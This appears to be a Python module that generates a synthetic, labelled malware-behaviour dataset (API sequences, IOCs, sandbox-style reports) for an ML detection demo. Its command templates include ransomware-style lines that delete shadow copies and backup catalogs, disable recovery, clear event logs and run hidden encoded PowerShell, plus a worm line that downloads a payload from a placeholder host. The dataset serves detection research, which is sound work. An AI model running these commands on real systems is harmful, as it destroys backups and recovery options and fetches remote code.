"""Generate a clearly-labelled synthetic behavioural malware dataset.

SAFETY
------
This module produces **synthetic metadata only**. It does not create, download
or execute malware, and it does not write executable files. API sequences and
IOCs are randomly sampled from static templates. All domains use reserved
``.example``/``.test`` names and all IPs use documentation or private ranges.

The output is a demo stand-in until a real pre-collected dataset is supplied.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import shutil
from collections import Counter
from pathlib import Path
from typing import Any, Mapping, Sequence

import numpy as np
import pandas as pd

from . import config
from .api_semantics import category_for, tags_for
from .data import CANONICAL_COLUMNS, LIST_COLUMNS
from .utils import ensure_dir, get_logger, save_json, set_global_seed

logger = get_logger(__name__)

DISCLAIMER = (
    "SYNTHETIC DATA - NOT REAL MALWARE. Generated for a university ML demo. "
    "No executable content is produced or executed."
)

DEFAULT_COUNTS: dict[str, int] = {
    "benign": 520,
    "ransomware": 300,
    "trojan": 420,
    "backdoor": 360,
    "worm": 380,
    "spyware": 340,
}

# ---------------------------------------------------------------------------
# API vocabulary
# ---------------------------------------------------------------------------
COMMON_START: dict[str, float] = {
    "LoadLibraryExW": 3,
    "GetProcAddress": 3,
    "GetSystemInfo": 2,
    "GetTickCount": 2,
    "NtClose": 2,
    "Sleep": 2,
    "GetLastError": 1,
}

COMMON_END: dict[str, float] = {
    "NtClose": 3,
    "CloseHandle": 2,
    "Sleep": 2,
    "GetTickCount": 1,
}

PHASES: dict[str, list[dict[str, float]]] = {
    "ransomware": [
        {
            "FindFirstFileW": 3, "FindNextFileW": 3, "GetLogicalDrives": 2,
            "GetDriveTypeW": 2, "GetVolumeInformationW": 1, "GetFileAttributesW": 2,
            "CreateToolhelp32Snapshot": 1, "Process32FirstW": 1, "Process32NextW": 1,
            "IsDebuggerPresent": 1, "NtQueryInformationProcess": 1,
        },
        {
            "CryptAcquireContextW": 3, "CryptGenKey": 2, "CryptEncrypt": 4,
            "CryptExportKey": 1, "BCryptOpenAlgorithmProvider": 1,
            "BCryptGenerateSymmetricKey": 1, "CryptStringToBinaryW": 1, "CryptDecrypt": 1,
        },
        {
            "CreateFileW": 4, "ReadFile": 3, "WriteFile": 3, "NtCreateFile": 2,
            "NtWriteFile": 2, "CryptEncrypt": 2, "MoveFileWithProgressW": 1,
            "DeleteFileW": 1, "SetFileAttributesW": 1,
        },
        {
            "ShellExecuteW": 1, "CreateProcessW": 2, "SystemParametersInfoW": 1,
            "RegSetValueExW": 2, "RegCreateKeyExW": 1, "Sleep": 2,
        },
        {"DeleteFileW": 2, "MoveFileWithProgressW": 2, "WriteFile": 1, "CloseHandle": 2, "Sleep": 1},
    ],
    "trojan": [
        {
            "CreateFileW": 3, "WriteFile": 2, "CopyFileW": 2, "RegCreateKeyExW": 2,
            "RegSetValueExW": 3, "CreateServiceW": 1, "OpenSCManagerW": 1, "StartServiceW": 1,
        },
        {
            "OpenProcess": 3, "VirtualAllocEx": 3, "WriteProcessMemory": 4,
            "CreateRemoteThread": 3, "VirtualProtectEx": 2, "NtMapViewOfSection": 1,
            "SetWindowsHookExW": 1, "IsDebuggerPresent": 1, "NtQueryInformationProcess": 1,
        },
        {
            "InternetOpenW": 2, "InternetConnectW": 2, "HttpOpenRequestW": 2,
            "HttpSendRequestW": 2, "InternetReadFile": 2, "URLDownloadToFileW": 2,
            "WinExec": 2, "CreateProcessW": 2, "LoadLibraryW": 1, "GetProcAddress": 2,
        },
        {
            "CreateToolhelp32Snapshot": 2, "Process32FirstW": 2, "Process32NextW": 2,
            "GetComputerNameW": 1, "GetUserNameW": 1, "GetSystemInfo": 1,
        },
        {"Sleep": 2, "CloseHandle": 3, "RegCloseKey": 2},
    ],
    "backdoor": [
        {
            "RegCreateKeyExW": 2, "RegSetValueExW": 3, "CreateServiceW": 1,
            "CopyFileW": 2, "CreateFileW": 2, "WriteFile": 2,
        },
        {
            "WSAStartup": 3, "socket": 3, "connect": 3, "send": 3, "recv": 3,
            "gethostbyname": 1, "DnsQuery_W": 1, "InternetOpenW": 1,
        },
        {
            "select": 2, "recv": 4, "send": 3, "WinHttpOpen": 1, "WinHttpConnect": 1,
            "WinHttpSendRequest": 2, "WinHttpReceiveResponse": 2, "WinHttpReadData": 2, "Sleep": 1,
        },
        {
            "CreateProcessW": 3, "CreatePipe": 2, "PeekNamedPipe": 2, "ReadFile": 3,
            "WriteFile": 3, "ShellExecuteW": 1, "WinExec": 1,
        },
        {
            "GetComputerNameW": 2, "GetUserNameW": 1, "GetSystemInfo": 1,
            "GetAdaptersInfo": 1, "CreateToolhelp32Snapshot": 1, "Process32FirstW": 1,
            "Process32NextW": 1,
        },
        {"closesocket": 2, "InternetCloseHandle": 1, "Sleep": 2},
    ],
    "worm": [
        {
            "FindFirstFileW": 3, "FindNextFileW": 3, "GetLogicalDrives": 3,
            "GetDriveTypeW": 2, "GetFileAttributesW": 2, "GetSystemInfo": 1,
        },
        {
            "CopyFileW": 4, "CreateFileW": 3, "WriteFile": 3,
            "MoveFileWithProgressW": 1, "SetFileAttributesW": 1,
        },
        {
            "WNetAddConnection2W": 2, "NetShareEnum": 2, "GetAdaptersInfo": 2,
            "socket": 3, "connect": 3, "send": 2, "recv": 2, "gethostbyname": 1,
        },
        {
            "RegCreateKeyExW": 2, "RegSetValueExW": 3, "CreateProcessW": 2,
            "WinExec": 2, "ShellExecuteW": 1,
        },
        {"FindFirstFileW": 2, "CopyFileW": 2, "CreateThread": 1, "Sleep": 2},
    ],
    "spyware": [
        {
            "CopyFileW": 1, "CreateFileW": 2, "WriteFile": 2,
            "RegCreateKeyExW": 1, "RegSetValueExW": 2,
        },
        {
            "SetWindowsHookExW": 4, "GetAsyncKeyState": 3, "GetKeyState": 2,
            "GetKeyboardState": 1, "GetForegroundWindow": 2, "GetWindowTextW": 2,
            "MapVirtualKeyW": 1,
        },
        {
            "OpenClipboard": 2, "GetClipboardData": 2, "CloseClipboard": 2,
            "BitBlt": 3, "GetDC": 2, "CreateCompatibleDC": 2,
            "CreateCompatibleBitmap": 2, "ReleaseDC": 1, "GetSystemMetrics": 1,
        },
        {
            "FindFirstFileW": 2, "FindNextFileW": 2, "GetUserNameW": 2,
            "GetComputerNameW": 1, "CreateToolhelp32Snapshot": 1,
            "Process32FirstW": 1, "Process32NextW": 1,
        },
        {
            "InternetOpenW": 2, "InternetConnectW": 2, "HttpOpenRequestW": 2,
            "HttpSendRequestW": 3, "InternetReadFile": 1, "WinHttpOpen": 1,
            "WinHttpConnect": 1, "WinHttpSendRequest": 2, "socket": 1, "connect": 1, "send": 2,
        },
        {"RegSetValueExW": 2, "Sleep": 2},
    ],
    "benign": [
        {
            "CoInitializeEx": 3, "OleInitialize": 2, "LoadLibraryExW": 2,
            "GetProcAddress": 2, "RegOpenKeyExW": 2, "RegQueryValueExW": 2,
            "SHGetFolderPathW": 1, "GetSystemInfo": 1,
        },
        {
            "CreateFileW": 3, "ReadFile": 3, "WriteFile": 2, "CloseHandle": 3,
            "SetWindowPos": 1, "MessageBoxW": 1, "GetSystemMetrics": 2,
            "GetDC": 1, "ReleaseDC": 1, "BitBlt": 1,
        },
        {
            "CoCreateInstance": 2, "CreateFileW": 2, "ReadFile": 2, "WriteFile": 2,
            "RegQueryValueExW": 1, "ShellExecuteW": 1,
        },
        {
            "InternetOpenW": 2, "InternetConnectW": 2, "HttpOpenRequestW": 2,
            "HttpSendRequestW": 2, "InternetReadFile": 2, "InternetCloseHandle": 1,
            "WinHttpOpen": 1, "WinHttpSendRequest": 1, "URLDownloadToFileW": 1,
        },
        {
            "CreateProcessW": 2, "ShellExecuteW": 1, "CreateToolhelp32Snapshot": 1,
            "Process32FirstW": 1, "Process32NextW": 1, "CreateThread": 1, "Sleep": 1,
        },
        {"CloseHandle": 2, "RegCloseKey": 2},
    ],
}

LENGTH_RANGES: dict[str, tuple[int, int]] = {
    "ransomware": (75, 145),
    "trojan": (55, 115),
    "backdoor": (65, 135),
    "worm": (60, 125),
    "spyware": (65, 130),
    "benign": (45, 105),
}

# ---------------------------------------------------------------------------
# IOC templates (all reserved/synthetic names)
# ---------------------------------------------------------------------------
USERS = ("alice", "bob", "carol", "dave", "erin", "finance", "hr", "public")
WORDS = ("alpha", "beta", "cloud", "sync", "update", "portal", "mail", "files", "backup", "auth")
VENDORS = ("contoso", "fabrikam", "northwind", "adventure", "tailspin")

FILE_TEMPLATES: dict[str, dict[str, list[str]]] = {
    "ransomware": {
        "created": [
            r"C:\Users\{user}\Documents\README_RESTORE_{n}.txt",
            r"C:\Users\{user}\Desktop\invoice_{n}.docx",
            r"D:\Shares\finance\Q{q}_report_{n}.xlsx",
            r"C:\Users\{user}\Pictures\photo_{n}.jpg",
            r"\\fileserver\hr\contract_{n}.pdf",
        ],
        "modified": [
            r"C:\Users\{user}\Documents\contract_{n}.pdf",
            r"D:\Shares\legal\case_{n}.docx",
            r"C:\Users\{user}\Documents\budget_{n}.xlsx",
            r"E:\Backup\archive_{n}.zip",
            r"C:\Users\{user}\Pictures\family_{n}.jpg",
        ],
        "deleted": [
            r"C:\Users\{user}\AppData\Local\Temp\~tmp_{n}.tmp",
            r"C:\ProgramData\shadowcopy_{n}.dat",
            r"C:\Windows\Temp\backup_{n}.log",
        ],
    },
    "trojan": {
        "created": [
            r"C:\ProgramData\{word}\svc_{n}.dll",
            r"C:\Users\{user}\AppData\Roaming\{word}\updater_{n}.exe",
            r"C:\Users\{user}\AppData\Local\Temp\install_{n}.dat",
        ],
        "modified": [
            r"C:\Windows\System32\drivers\etc\hosts",
            r"C:\Users\{user}\AppData\Roaming\{word}\config_{n}.json",
        ],
        "deleted": [r"C:\Users\{user}\AppData\Local\Temp\install_{n}.tmp"],
    },
    "backdoor": {
        "created": [
            r"C:\ProgramData\{word}\agent_{n}.exe",
            r"C:\Users\{user}\AppData\Roaming\{word}\cache_{n}.bin",
            r"C:\Windows\Temp\{word}_{n}.log",
        ],
        "modified": [
            r"C:\Users\{user}\AppData\Roaming\{word}\config.ini",
            r"C:\ProgramData\{word}\state_{n}.dat",
        ],
        "deleted": [r"C:\Windows\Temp\{word}_{n}.tmp"],
    },
    "worm": {
        "created": [
            r"C:\Users\Public\{word}_{n}.exe",
            r"\\fileserver\share\{word}_{n}.exe",
            r"E:\autorun_{n}.inf",
            r"C:\Windows\Temp\{word}_{n}.dll",
        ],
        "modified": [
            r"\\fileserver\share\readme_{n}.txt",
            r"C:\Users\{user}\Documents\{word}_{n}.doc",
        ],
        "deleted": [r"C:\Users\{user}\AppData\Local\Temp\{word}_{n}.tmp"],
    },
    "spyware": {
        "created": [
            r"C:\Users\{user}\AppData\Local\Temp\cap_{n}.png",
            r"C:\ProgramData\{word}\keylog_{n}.dat",
            r"C:\Users\{user}\AppData\Roaming\{word}\clip_{n}.txt",
        ],
        "modified": [
            r"C:\Users\{user}\AppData\Roaming\{word}\settings_{n}.ini",
            r"C:\Users\{user}\AppData\Local\{word}\cache_{n}.db",
        ],
        "deleted": [r"C:\Users\{user}\AppData\Local\Temp\cap_{n}.tmp"],
    },
    "benign": {
        "created": [
            r"C:\Users\{user}\Documents\notes_{n}.txt",
            r"C:\Users\{user}\Downloads\setup_{n}.msi",
            r"C:\Users\{user}\AppData\Local\{vendor}\cache_{n}.dat",
            r"C:\Users\{user}\Pictures\screenshot_{n}.png",
            r"C:\ProgramData\{vendor}\logs\app_{n}.log",
        ],
        "modified": [
            r"C:\Users\{user}\Documents\report_{n}.docx",
            r"C:\Users\{user}\AppData\Roaming\{vendor}\config_{n}.json",
            r"C:\ProgramData\{vendor}\logs\session_{n}.log",
        ],
        "deleted": [r"C:\Users\{user}\AppData\Local\Temp\download_{n}.tmp"],
    },
}

REGISTRY_TEMPLATES: dict[str, list[str]] = {
    "ransomware": [
        r"HKCU\Control Panel\Desktop\Wallpaper",
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\{word}_{n}",
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\LegalNoticeText",
        r"HKCU\Software\{word}\note_{n}",
    ],
    "trojan": [
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\{word}_{n}",
        r"HKLM\SYSTEM\CurrentControlSet\Services\{word}svc",
        r"HKLM\SOFTWARE\Classes\CLSID\{{guid}}\InprocServer32",
        r"HKCU\Software\{word}\install_{n}",
    ],
    "backdoor": [
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\{word}_agent",
        r"HKLM\SYSTEM\CurrentControlSet\Services\{word}agent",
        r"HKCU\Software\{word}\c2_{n}",
    ],
    "worm": [
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\{word}_worm",
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce\{word}_{n}",
        r"HKLM\SYSTEM\CurrentControlSet\Services\{word}share",
    ],
    "spyware": [
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\{word}_monitor",
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\{word}_{n}",
        r"HKCU\Software\{word}\capture_{n}",
    ],
    "benign": [
        r"HKCU\Software\{vendor}\{word}\Settings",
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\{vendor}{n}",
        r"HKCU\Software\{vendor}\{word}\RecentFiles",
        r"HKLM\SOFTWARE\{vendor}\{word}\InstallPath",
    ],
}

CHILD_TEMPLATES: dict[str, list[str]] = {
    "ransomware": [
        "vssadmin.exe delete shadows /all /quiet",
        "bcdedit.exe /set {{default}} recoveryenabled No",
        "wbadmin.exe delete catalog -quiet",
        "cmd.exe /c wevtutil cl System",
        "powershell.exe -NoP -NonI -W Hidden -Enc {b64}",
    ],
    "trojan": [
        r"rundll32.exe C:\ProgramData\{word}\svc_{n}.dll,Start",
        r"regsvr32.exe /s C:\ProgramData\{word}\svc_{n}.dll",
        "powershell.exe -NoP -Enc {b64}",
        "cmd.exe /c start /min {word}.exe",
    ],
    "backdoor": [
        "cmd.exe /c whoami",
        "cmd.exe /c ipconfig /all",
        "cmd.exe /c net user",
        "powershell.exe -c Get-Process",
        "cmd.exe /c systeminfo",
    ],
    "worm": [
        r"net.exe use \\10.0.{octet}.{octet}\IPC$",
        r"cmd.exe /c copy {word}.exe \\fileserver\share\\",
        "powershell.exe -c Invoke-WebRequest http://update.{word}.example/payload.ps1",
        r"cmd.exe /c dir \\fileserver\share",
    ],
    "spyware": [
        "cmd.exe /c tasklist",
        "powershell.exe -c Get-Process",
        "cmd.exe /c dir C:\\Users",
        "powershell.exe -c Get-Clipboard",
    ],
    "benign": [
        r"msiexec.exe /i C:\Users\{user}\Downloads\setup_{n}.msi /quiet",
        "explorer.exe",
        "OfficeClickToRun.exe /update",
        "chrome.exe --type=renderer",
        r"notepad.exe C:\Users\{user}\Documents\notes_{n}.txt",
    ],
}

INJECTION_TARGETS: dict[str, list[str]] = {
    "ransomware": ["lsass.exe"],
    "trojan": ["explorer.exe", "svchost.exe", "winword.exe", "lsass.exe"],
    "backdoor": ["svchost.exe", "explorer.exe"],
    "spyware": ["chrome.exe", "firefox.exe", "winword.exe"],
    "worm": [],
    "benign": ["chrome.exe"],
}

DOMAIN_TEMPLATES: dict[str, list[str]] = {
    "ransomware": ["pay-{n}.restore-{word}.example", "portal-{n}.unlock-{word}.example"],
    "trojan": ["cdn-{n}.{word}.example", "dl-{n}.{word}.test"],
    "backdoor": ["c2-{n}.sync-{word}.example", "relay-{n}.{word}.test"],
    "worm": ["{letters}{n}.{word}.example", "scan-{n}.{word}.invalid"],
    "spyware": ["telemetry-{n}.{word}.example", "img-{n}.{word}.test"],
    "benign": ["update.{vendor}.example", "www.{word}.example", "fonts.{word}.invalid"],
}

PORT_POOLS: dict[str, list[tuple[int, float]]] = {
    "ransomware": [(443, 4), (80, 2), (8080, 1), (8443, 2), (9001, 1)],
    "trojan": [(80, 3), (443, 3), (8080, 2), (4444, 1)],
    "backdoor": [(443, 3), (8443, 3), (4444, 2), (1337, 1), (53, 1)],
    "worm": [(445, 4), (139, 2), (80, 2), (443, 2), (22, 1)],
    "spyware": [(443, 4), (80, 2), (8080, 1)],
    "benign": [(443, 4), (80, 3), (53, 1)],
}

IOC_PROFILE: dict[str, dict[str, Any]] = {
    "ransomware": {
        "created": (6, 16), "modified": (15, 32), "deleted": (5, 14),
        "registry": (2, 7), "registry_delete": (0, 2),
        "dns": (0, 3), "http": (0, 3), "ips": (0, 3), "ports": (1, 3),
        "children": (2, 5), "inject": (0, 1),
    },
    "trojan": {
        "created": (4, 10), "modified": (4, 12), "deleted": (0, 3),
        "registry": (1, 5), "registry_delete": (0, 1),
        "dns": (1, 5), "http": (1, 4), "ips": (1, 4), "ports": (1, 3),
        "children": (1, 3), "inject": (1, 3),
    },
    "backdoor": {
        "created": (3, 9), "modified": (2, 8), "deleted": (0, 2),
        "registry": (1, 5), "registry_delete": (0, 1),
        "dns": (2, 8), "http": (2, 6), "ips": (2, 7), "ports": (2, 4),
        "children": (1, 4), "inject": (0, 2),
    },
    "worm": {
        "created": (6, 15), "modified": (5, 15), "deleted": (1, 4),
        "registry": (2, 6), "registry_delete": (0, 1),
        "dns": (3, 10), "http": (1, 4), "ips": (4, 10), "ports": (2, 4),
        "children": (1, 3), "inject": (0, 0),
    },
    "spyware": {
        "created": (4, 10), "modified": (3, 9), "deleted": (0, 2),
        "registry": (1, 5), "registry_delete": (0, 1),
        "dns": (1, 5), "http": (2, 6), "ips": (2, 6), "ports": (1, 3),
        "children": (0, 2), "inject": (1, 2),
    },
    "benign": {
        "created": (3, 12), "modified": (3, 10), "deleted": (0, 2),
        "registry": (2, 7), "registry_delete": (0, 1),
        "dns": (1, 5), "http": (1, 5), "ips": (1, 4), "ports": (1, 3),
        "children": (1, 3), "inject": (0, 0),
    },
}

SCORE_PROFILE: dict[str, tuple[float, float]] = {
    "benign": (0.4, 3.0),
    "ransomware": (7.8, 10.0),
    "trojan": (6.5, 9.4),
    "backdoor": (7.0, 9.6),
    "worm": (6.8, 9.5),
    "spyware": (5.8, 8.8),
}

SIZE_PROFILE: dict[str, tuple[int, int]] = {
    "benign": (800_000, 12_000_000),
    "ransomware": (120_000, 2_500_000),
    "trojan": (60_000, 1_800_000),
    "backdoor": (45_000, 900_000),
    "worm": (30_000, 700_000),
    "spyware": (80_000, 2_200_000),
}

DURATION_PROFILE: dict[str, tuple[int, int]] = {
    "benign": (35, 150),
    "ransomware": (80, 260),
    "trojan": (45, 160),
    "backdoor": (90, 300),
    "worm": (60, 200),
    "spyware": (90, 280),
}

OTHER_APIS: tuple[str, ...] = tuple(
    sorted({api for phases in PHASES.values() for phase in phases for api in phase})
)


# ---------------------------------------------------------------------------
# Sampling helpers
# ---------------------------------------------------------------------------
def _weighted_sample(rng: np.random.Generator, weights: Mapping[str, float], k: int) -> list[str]:
    apis = list(weights)
    probabilities = np.asarray([weights[api] for api in apis], dtype=float)
    probabilities /= probabilities.sum()
    return list(rng.choice(apis, size=k, replace=True, p=probabilities))


def _fake_base64(rng: np.random.Generator) -> str:
    """Short innocuous placeholder, never a real payload."""
    raw = bytes(rng.integers(0, 256, size=18, dtype=np.uint8))
    return base64.b64encode(raw).decode("ascii").rstrip("=")


def _fill_template(template: str, rng: np.random.Generator, index: int) -> str:
    return template.format(
        n=index,
        user=str(rng.choice(USERS)),
        word=str(rng.choice(WORDS)),
        vendor=str(rng.choice(VENDORS)),
        q=int(rng.integers(1, 5)),
        octet=int(rng.integers(1, 255)),
        letters="".join(rng.choice(list("abcdefghijklmnopqrstuvwxyz"), size=6)),
        guid=f"{rng.integers(0, 0xFFFFFFFF):08x}-{rng.integers(0, 0xFFFF):04x}",
        b64=_fake_base64(rng),
    )


def _make_paths(
    rng: np.random.Generator,
    templates: Sequence[str],
    count: int,
) -> list[str]:
    values: list[str] = []
    for index in range(count):
        template = templates[index % len(templates)]
        value = _fill_template(template, rng, index + 1)
        if value in values:
            value = f"{value}.{index + 1}"
        values.append(value)
    return list(dict.fromkeys(values))


def _make_domains(rng: np.random.Generator, templates: Sequence[str], count: int) -> list[str]:
    return _make_paths(rng, templates, count)


def _make_ips(rng: np.random.Generator, family: str, count: int) -> list[str]:
    if count <= 0:
        return []
    values: list[str] = []
    prefixes = ("192.0.2.", "198.51.100.", "203.0.113.")
    for index in range(count):
        if family == "worm" and rng.random() < 0.45:
            values.append(f"10.0.{int(rng.integers(0, 20))}.{int(rng.integers(1, 255))}")
        else:
            values.append(f"{prefixes[index % len(prefixes)]}{int(rng.integers(1, 255))}")
    return list(dict.fromkeys(values))


def _make_ports(rng: np.random.Generator, family: str, count: int) -> list[int]:
    if count <= 0:
        return []
    pool = PORT_POOLS[family]
    candidates = [port for port, _ in pool]
    weights = np.asarray([weight for _, weight in pool], dtype=float)
    probabilities = weights / weights.sum()
    ports = [int(rng.choice(candidates, p=probabilities)) for _ in range(count)]
    return sorted(set(ports))


def _make_children(
    rng: np.random.Generator,
    family: str,
    count: int,
    paths: Sequence[str],
) -> list[str]:
    if count <= 0:
        return []
    commands: list[str] = []
    for index in range(count):
        template = CHILD_TEMPLATES[family][index % len(CHILD_TEMPLATES[family])]
        command = _fill_template(template, rng, index + 1)
        if paths and "{word}" in command:
            command = command.replace("{word}", Path(paths[index % len(paths)]).stem[:12])
        commands.append(command)
    return list(dict.fromkeys(commands))


def _make_registry(rng: np.random.Generator, family: str, count: int) -> list[str]:
    return _make_paths(rng, REGISTRY_TEMPLATES[family], count)


def _randint(rng: np.random.Generator, bounds: tuple[int, int]) -> int:
    low, high = bounds
    return int(rng.integers(low, high + 1))


# ---------------------------------------------------------------------------
# Sequence + IOC generation
# ---------------------------------------------------------------------------
def sample_sequence(
    family: str,
    rng: np.random.Generator,
    *,
    evasive: bool = False,
) -> list[str]:
    """Sample one ordered, family-conditioned API sequence."""
    low, high = LENGTH_RANGES[family]
    target = int(rng.integers(low, high + 1))
    if evasive:
        target = int(rng.integers(12, 26))

    sequence = _weighted_sample(rng, COMMON_START, int(rng.integers(4, 9)))
    phases = PHASES[family][:1] if evasive else PHASES[family]
    phase_index = 0
    while len(sequence) < target:
        phase = phases[phase_index % len(phases)]
        block = _weighted_sample(rng, phase, int(rng.integers(2, 7)))
        sequence.extend(block)
        phase_index += 1
    sequence = sequence[:target]
    sequence.extend(_weighted_sample(rng, COMMON_END, int(rng.integers(1, 4))))

    # Light noise: replace a few calls with unrelated APIs from the global vocabulary.
    noise_count = max(0, int(len(sequence) * 0.025))
    for position in rng.choice(len(sequence), size=noise_count, replace=False):
        sequence[int(position)] = str(rng.choice(OTHER_APIS))
    return sequence


def derive_iocs(
    family: str,
    sequence: Sequence[str],
    rng: np.random.Generator,
    *,
    evasive: bool = False,
) -> dict[str, list[Any]]:
    """Derive plausible IOC lists from the API sequence and family profile."""
    profile = IOC_PROFILE[family]
    tag_counts: Counter[str] = Counter()
    for api in sequence:
        tag_counts.update(tags_for(api))

    created_n = _randint(rng, profile["created"]) + min(6, tag_counts["file_create"] // 3)
    modified_n = _randint(rng, profile["modified"]) + min(8, tag_counts["file_write"] // 3)
    deleted_n = _randint(rng, profile["deleted"]) + min(4, tag_counts["file_delete"] // 3)
    registry_n = _randint(rng, profile["registry"]) + min(3, tag_counts["registry_set"] // 4)
    registry_del_n = _randint(rng, profile["registry_delete"])
    dns_n = _randint(rng, profile["dns"]) + min(6, (tag_counts["dns"] + tag_counts["http"]) // 4)
    http_n = _randint(rng, profile["http"]) + min(5, tag_counts["http"] // 5)
    ip_n = _randint(rng, profile["ips"]) + min(5, tag_counts["connect"] // 4)
    port_n = _randint(rng, profile["ports"])
    child_n = _randint(rng, profile["children"]) + min(2, tag_counts["process_create"] // 6)
    inject_n = _randint(rng, profile["inject"])

    created = _make_paths(rng, FILE_TEMPLATES[family]["created"], min(created_n, 40))
    modified = _make_paths(rng, FILE_TEMPLATES[family]["modified"], min(modified_n, 50))
    deleted = _make_paths(rng, FILE_TEMPLATES[family]["deleted"], min(deleted_n, 25))
    registry = _make_registry(rng, family, min(registry_n, 20))
    registry_deleted = _make_registry(rng, family, min(registry_del_n, 6)) if registry_del_n else []
    domains = _make_domains(rng, DOMAIN_TEMPLATES[family], min(dns_n, 20))
    ips = _make_ips(rng, family, min(ip_n, 15))
    ports = _make_ports(rng, family, min(port_n, 8))
    children = _make_children(rng, family, min(child_n, 6), created + modified)
    injected = list(
        dict.fromkeys(
            str(rng.choice(INJECTION_TARGETS[family]))
            for _ in range(min(inject_n, 4))
            if INJECTION_TARGETS[family]
        )
    )

    http_hosts: list[str] = []
    for domain in domains[: min(len(domains), max(http_n, 0))]:
        path = str(rng.choice(["update", "gate", "report", "img", "api", "download"]))
        http_hosts.append(f"https://{domain}/{path}")
    if len(http_hosts) < http_n:
        extra = _make_domains(rng, DOMAIN_TEMPLATES[family], http_n - len(http_hosts))
        http_hosts.extend(extra)

    # Simulate incomplete sandbox telemetry.
    if rng.random() < 0.08 or evasive:
        domains, http_hosts, ips, ports = [], [], [], []
    if rng.random() < 0.05:
        registry, registry_deleted = [], []
    if rng.random() < 0.03:
        created, modified, deleted = [], [], []
        domains, http_hosts, ips, ports = [], [], [], []
        registry, registry_deleted, children, injected = [], [], [], []
    if evasive:
        created = created[: max(1, len(created) // 3)]
        modified = modified[: max(1, len(modified) // 3)]
        deleted = deleted[:1]

    return {
        "created_files": list(dict.fromkeys(created)),
        "modified_files": list(dict.fromkeys(modified)),
        "deleted_files": list(dict.fromkeys(deleted)),
        "registry_keys": list(dict.fromkeys(registry)),
        "registry_deletes": list(dict.fromkeys(registry_deleted)),
        "dns_queries": list(dict.fromkeys(domains)),
        "http_hosts": list(dict.fromkeys(http_hosts)),
        "ip_addresses": list(dict.fromkeys(ips)),
        "ports": ports,
        "child_processes": children,
        "injected_processes": injected,
    }


def generate_dataset(
    n_per_family: Mapping[str, int] | None = None,
    *,
    seed: int = config.RANDOM_SEED,
    include_duplicates: bool = True,
    evasive_rate: float = 0.02,
) -> pd.DataFrame:
    """Generate the synthetic sample table in canonical schema order."""
    set_global_seed(seed)
    rng = np.random.default_rng(seed)
    counts = dict(n_per_family or DEFAULT_COUNTS)
    missing = set(counts) - set(config.FAMILIES)
    if missing:
        raise ValueError(f"Unknown families: {sorted(missing)}")

    rows: list[dict[str, Any]] = []
    for family in config.FAMILIES:
        n_samples = int(counts.get(family, 0))
        for index in range(n_samples):
            evasive = rng.random() < evasive_rate
            sequence = sample_sequence(family, rng, evasive=evasive)
            iocs = derive_iocs(family, sequence, rng, evasive=evasive)
            score_low, score_high = SCORE_PROFILE[family]
            size_low, size_high = SIZE_PROFILE[family]
            duration_low, duration_high = DURATION_PROFILE[family]

            row: dict[str, Any] = {
                "sample_id": f"syn-{family[:3]}-{index + 1:04d}",
                "family": family,
                "api_sequence": sequence,
                **iocs,
                "source": "synthetic",
                "source_format": "synthetic",
                "source_file": "api_sequences.csv",
                "has_order": True,
                "sandbox_score": round(float(rng.uniform(score_low, score_high)), 2),
                "sample_size_bytes": int(rng.integers(size_low, size_high)),
                "sandbox_duration_sec": int(rng.integers(duration_low, duration_high)),
            }
            if rng.random() < 0.05:
                row["sandbox_score"] = np.nan
            if rng.random() < 0.03:
                row["sample_size_bytes"] = np.nan
            if rng.random() < 0.02:
                row["sandbox_duration_sec"] = np.nan
            rows.append(row)

    frame = pd.DataFrame(rows)
    if include_duplicates:
        frame = _add_duplicate_samples(frame, rng, n_exact=40, n_near=30)

    frame = frame.loc[:, list(CANONICAL_COLUMNS)].reset_index(drop=True)
    logger.info(
        "Generated %d synthetic samples across %d families (seed=%d)",
        len(frame),
        frame["family"].nunique(),
        seed,
    )
    return frame


def _add_duplicate_samples(
    frame: pd.DataFrame,
    rng: np.random.Generator,
    *,
    n_exact: int = 40,
    n_near: int = 30,
) -> pd.DataFrame:
    """Append exact and near duplicates so leakage checks have something to find."""
    extras: list[dict[str, Any]] = []
    base = frame.reset_index(drop=True)

    exact_idx = rng.choice(len(base), size=min(n_exact, len(base)), replace=False)
    for idx in exact_idx:
        row = base.iloc[int(idx)].to_dict()
        row["sample_id"] = f"{row['sample_id']}-dup"
        extras.append(row)

    near_idx = rng.choice(len(base), size=min(n_near, len(base)), replace=False)
    for idx in near_idx:
        row = base.iloc[int(idx)].to_dict()
        row["sample_id"] = f"{row['sample_id']}-near"
        sequence = list(row["api_sequence"])
        if sequence:
            positions = rng.choice(len(sequence), size=min(2, len(sequence)), replace=False)
            for position in positions:
                sequence[int(position)] = str(rng.choice(OTHER_APIS))
        row["api_sequence"] = sequence
        extras.append(row)

    if not extras:
        return frame
    return pd.concat([frame, pd.DataFrame(extras)], ignore_index=True)


# ---------------------------------------------------------------------------
# Output writers
# ---------------------------------------------------------------------------
def _lists_to_text(frame: pd.DataFrame) -> pd.DataFrame:
    output = frame.copy()
    for column in LIST_COLUMNS:
        output[column] = output[column].apply(
            lambda values: ";".join(str(value) for value in values) if isinstance(values, (list, tuple)) else values
        )
    return output


def write_synthetic_csv(frame: pd.DataFrame, path: Path = config.SYNTHETIC_CSV_PATH) -> Path:
    """Write the demo CSV with ``;``-separated list columns."""
    ensure_dir(path.parent)
    _lists_to_text(frame).to_csv(path, index=False, encoding="utf-8")
    logger.info("Wrote synthetic CSV: %s (%d rows)", path, len(frame))
    return path


def _build_cuckoo_report(row: pd.Series, report_id: int, rng: np.random.Generator) -> dict[str, Any]:
    """Build a Cuckoo/CAPE-shaped JSON report from one canonical sample."""
    family = str(row["family"])
    sequence = list(row["api_sequence"])
    created = list(row["created_files"])
    modified = list(row["modified_files"])
    deleted = list(row["deleted_files"])
    registry = list(row["registry_keys"])
    domains = list(row["dns_queries"])
    http_hosts = list(row["http_hosts"])
    ips = list(row["ip_addresses"])
    ports = list(row["ports"])
    children = list(row["child_processes"])
    injected = list(row["injected_processes"])

